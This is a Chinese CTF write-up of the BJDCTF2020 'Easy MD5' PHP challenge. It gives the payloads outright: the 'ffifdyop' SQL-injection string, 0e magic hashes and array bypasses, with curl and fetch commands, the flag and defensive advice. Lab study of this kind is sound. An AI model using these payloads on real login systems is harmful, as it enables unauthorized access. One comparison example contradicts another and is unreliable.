---
title: "【web】 BJDCTF2020-EasyMD5 MD5三连绕过 true注入+0e魔法哈希+数组强比较"
date: 2026-12-31 11:30:00
tags:
  - CTF
  - PHP弱类型
  - MD5绕过
  - SQL注入
  - 0e魔法哈希
categories: CTF2-CTF-web
---

# [BJDCTF2020] Easy MD5 — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | BJDCTF 2020 |
| 平台 | CTF2（`env.ctf2.wetolink.com` 动态靶机，带倒计时） |
| 分类 | WEB / PHP / **弱类型特性**、WEB / SQL注入 / **基本注入** |
| 难度 | 简单（1 分，881 人解出） |
| 页面指纹 | PHP 7.3.13；根路径 JS 跳 `leveldo4.php` |
| 考点 | MD5 三种姿势连环绕过：`md5($pass,true)` 原始字节注入 → `==` 弱比较 0e 魔法哈希 → `===` 强比较数组绕过 |
| 提示藏法 | 三关三样：响应头自定义 `Hint:` → HTML 注释 → `highlight_file` 明牌 |
| 工具 | 浏览器 + F12 Console（Hackbar/curl 备选） |

## 二、考点判断

首页只有一个输入框（`name=password`），右键源码除了 CSS 一无所有。**先翻提示三件套**：响应头 / HTML 注释 / 页面正文。这题的破题点在第一样——响应头里有条非标准头：

```
GET /leveldo4.php
...
X-Powered-By: PHP/7.3.13
Hint: select * from 'admin' where password=md5($pass,true)
```

`md5($pass, true)` 的第二个参数 `true` 是全部题眼——它让 md5 返回 **16 字节原始二进制**而不是 32 位十六进制串，这个二进制会被**直接拼进 SQL**，天然注入面。加上两个标签（弱类型 + 基本注入），题型定型为 **MD5 三连绕过**。

> 提示藏法速查（本题三关各用一种，按此顺序翻）：
> ① 响应头自定义字段（`curl -I` 或 Network → Response Headers，右键查看源代码**看不到**）
> ② HTML 注释 `<!-- -->`（Ctrl+U）
> ③ `highlight_file` 直接亮源码

## 三、攻击流程（三关）

### 第一关：`md5($pass, true)` → SQL 注入

查看响应报文里面的报文响应头hint：select * from 'admin' where password=md5($pass,true)

`md5($pass, true)` 返回原始 16 字节。找一个字符串，其 md5 原始值里恰好含有 `'or'6` 这类可注入字节序列——`ffifdyop` 就是：

```
md5('ffifdyop', true) = 'or'6\xc8]\x99\xf4\xd1...
（十六进制形态：276f722736c95d99e921722cf9ed2c21，开头 27 6f 72 = 'or'）
```

拼进 SQL：

```
select * from 'admin' where password=''or'6...'
                                      └─ 恒真 → 登录成功
```

payload（GET，与表单一致）：

```
leveldo4.php?password=ffifdyop
```

成功标志：响应尾部追加 `<script>window.location.replace('./levels91.php')</script>`，自动跳第二关。

### 第二关：`md5($a) == md5($b)` 弱比较 → 0e 魔法哈希

`levels91.php` 页面显示 `Do You Like MD5?`，真代码藏在 HTML 顶部注释里：

```php
<!--
$a = $GET['a'];
$b = $_GET['b'];
if($a != $b && md5($a) == md5($b)){
    // wow, glzjin wants a girl friend.
-->
```

要求：**a≠b 且 md5(a) == md5(b)**。突破口是弱比较 `==` 对 `0e` 开头字符串的处理——PHP 会把 `0e+纯数字` 当科学计数法（0×10^n = 0）：

```
md5('240610708') = 0e462097431903509062755326663029
md5('QNKCDZO')   = 0e83040097144918781748...
0e462... == 0e830...  →  0 == 0  →  true
```

payload：

```
levels91.php?a=240610708&b=QNKCDZO
```

（备用魔法哈希：`s878926199a`/`s155964671a`/`s214587387a`/`s1091221200a` 等，0e 开头一族任选两个。数组写法 `?a[]=1&b[]=2` 同样能过，原理同第三关。）

成功标志：跳转 `levell14.php`。

### 第三关：`md5($a) === md5($b)` 强比较 → 数组绕过

`levell14.php` 直接 `highlight_file` 明牌：

```php
<?php
error_reporting(0);
include "flag.php";
highlight_file(__FILE__);
if($_POST['param1'] !== $_POST['param2']
   && md5($_POST['param1']) === md5($_POST['param2'])){
    echo $flag;
}
```

`===` 强比较挡死 0e 玩法（`'0e462...' === '0e830...'` 字符串不同就是不同）。换**数组**：

- `md5()` 收到数组不报错终止（warning 被 `error_reporting(0)` 吞掉），返回 **NULL**；
- `md5(['1']) === md5(['2'])` → `NULL === NULL` → **true**；
- `['1'] !== ['2']` → **true**。

payload（注意是 POST、参数名带 `[]`）：

```
POST /levell14.php
Content-Type: application/x-www-form-urlencoded

param1[]=1&param2[]=2
```

响应尾部直接回显 flag。

## 四、实录

| 关 | 请求 | 关键响应 |
|---|---|---|
| 1 | `GET /leveldo4.php?password=ffifdyop` | 响应体尾部追加 `window.location.replace('./levels91.php')` |
| 2 | `GET /levels91.php?a=240610708&b=QNKCDZO` | 浏览器跳转 → `levell14.php` |
| 3 | `POST /levell14.php`，body `param1[]=1&param2[]=2` | 响应尾部：`CTF2{c8ab3c88-d2fb-40c5-a981-cea3250291c5}` |

第三关实测响应（原始体，长度 1507）：

```
<code>...highlight_file 染色源码...</code>CTF2{c8ab3c88-d2fb-40c5-a981-cea3250291c5}
```

源码染色段和 flag 同页回显——`echo $flag` 紧跟在 `highlight_file` 输出之后，翻到响应体最底部即可。

## 五、完整直通命令

**浏览器版（三步地址栏）**：

```
1) https://<靶机>/leveldo4.php?password=ffifdyop
2) https://<靶机>/levels91.php?a=240610708&b=QNKCDZO
3) https://<靶机>/levell14.php  → F12 Console:
   fetch("/levell14.php",{method:"POST",body:"param1[]=1&param2[]=2"})
     .then(r=>r.text()).then(t=>console.log(t.match(/CTF2\{[^}]+\}/)[0]))
```

**curl 版**：

```powershell
$B = "https://<靶机>"
curl.exe -s -I "$B/leveldo4.php"                      # 看响应头里的 Hint
curl.exe -s "$B/leveldo4.php?password=ffifdyop"
curl.exe -s "$B/levels91.php?a=240610708&b=QNKCDZO"
curl.exe -s -X POST -d "param1[]=1&param2[]=2" "$B/levell14.php"
```

**Hackbar 版**：第三关 URL 填 `levell14.php`，POST data 填 `param1[]=1&param2[]=2`。

## 六、踩坑 / 对照记录

1. **提示找不到**：第一关的 `Hint` 在响应头里，右键查看源代码永远看不到。判据：页面裸得只剩输入框时，先 `curl -I` / Network → Response Headers。本题三关的提示分别藏三处（响应头 / HTML 注释 / highlight_file），是一种出题套路。
2. **第二关注释里的 `$GET['a']` 少下划线**：注释是"提示"不是"真代码"，不会被执行；照它理解逻辑即可，别被手误带偏（真代码是 `$_GET`）。
3. **第三关先试了 0e 魔法哈希会失败**：`===` 强比较下 `'0e462...' === '0e830...'` 不成立。判型口诀：**见 `==` 用 0e 或数组；见 `===` 只能数组**。
4. **POST 参数名必须带 `[]`**：`param1=1` 传的是字符串，`param1[]=1` 才是数组——少写两个方括号，md5 拿到的就是普通字符串，绕不过 `===`。
5. **数组绕过的双条件都要成立**：`md5(array)` 返回 NULL 依赖 `error_reporting(0)` 吞 warning；若目标页面开着报错，warning 会先打出来污染输出（但比较仍成立）。
6. **`md5($pass,true)` 的注入串不止 ffifdyop**：`12958192621165157` 也是知名的一个（原始值含 `\x06\x12\x01...`）。原理相同：**找 md5 原始字节里含 SQL 元字符的字符串**，本地可暴力枚举前几百万个字符串自动发现。

## 七、知识点总结

### 7.1 MD5 三种姿势对照表（本题骨架）

| 写法 | 行为 | 攻击面 | 本关 |
|---|---|---|---|
| `md5($x)` | 32 位十六进制字符串 | 0e 魔法哈希（`==`）/ 数组（`==`、`===`） | 第 2、3 关 |
| `md5($x, true)` | **16 字节原始二进制** | 拼进 SQL 即注入 | 第 1 关 |
| `md5(md5($x))` | 双重哈希 | 部分系统用它存密码，弱化彩虹表 | 未考 |

### 7.2 PHP 弱比较速查（`==` 的坑）

```
'0e462...' == '0e830...'   → true   （科学计数法 0==0）
'240610708' != 'QNKCDZO'   → true   （字符串不等）
0 == 'abc'                 → false
'abc' == 0                 → true   （字符串转数字失败按 0）
NULL == false == 0 == ''  → 全部互相相等
```

`===` 则要求类型和值都相同——字符串之间比内容，NULL === NULL 成立。

### 7.3 0e 魔法哈希家族（积累清单）

| 字符串 | md5 |
|---|---|
| `240610708` | 0e462097431903509062755326663029 |
| `QNKCDZO` | 0e83040097144918781748 |
| `s878926199a` | 0e7420098... |
| `s155964671a` | 0e4310415... |
| `s214587387a` | 0e8482404... |
| `s1091221200a` | 0e8935015... |

任取两个不同成员即可通过 `a!=b && md5(a)==md5(b)` 型判断。这类串可离线暴力枚举生成，不必死记。

### 7.4 数组绕过通杀表

| 函数 | 传入数组时 | 可绕过的比较 |
|---|---|---|
| `md5()` | 返回 NULL（warning） | `==`、`===`、`!=`、`!==` |
| `sha1()` | 返回 NULL（warning） | 同上 |
| `strcmp()` | 返回 NULL + warning（PHP<8） | `==`（`NULL==0`） |

条件：两个参数都是数组且元素不同（保证 `!==` 成立）。

### 7.5 防御视角（写报告时直接摘）

1. 密码校验**禁止拼接 SQL**，一律参数化；`md5($pass,true)` 这种"原始字节直拼"写法更是双重错误；
2. 哈希比较用 `hash_equals()`（恒时比较）代替 `==`/`===`——顺带免疫时序攻击；
3. 输入类型校验：期待标量的参数先 `is_string()`/`is_numeric()` 过滤，数组根本不该进比较函数；
4. `error_reporting(0)` 只是让攻击者舒服（吞掉本可暴露的 warning），生产环境应记录日志而不是静默；
5. 响应头不放过敏感信息：自定义 `Hint`、`X-Powered-By` 都属于信息泄露，应统一清理。

## 八、Flag

```
CTF2{c8ab3c88-d2fb-40c5-a981-cea3250291c5}
```

## 附录 A：三关速查卡

| 关 | 文件 | 提示位置 | 判断 | payload |
|---|---|---|---|---|
| 1 | leveldo4.php | 响应头 `Hint:` | `password=md5($pass,true)` 拼接 | `password=ffifdyop` |
| 2 | levels91.php | HTML 注释 | `$a!=$b && md5($a)==md5($b)` | `a=240610708&b=QNKCDZO` |
| 3 | levell14.php | highlight_file | `!== && md5()===md5()` | POST `param1[]=1&param2[]=2` |

## 附录 B：判型口诀

```
见 md5($x, true)   → 想注入（找原始字节含 'or 的串）
见 ==              → 0e 魔法哈希 或 数组，都行
见 ===            → 只能数组（NULL===NULL）
见 strcmp(...)    → 数组（NULL==0）
两个都要"不等"    → 数组元素给不同值
```
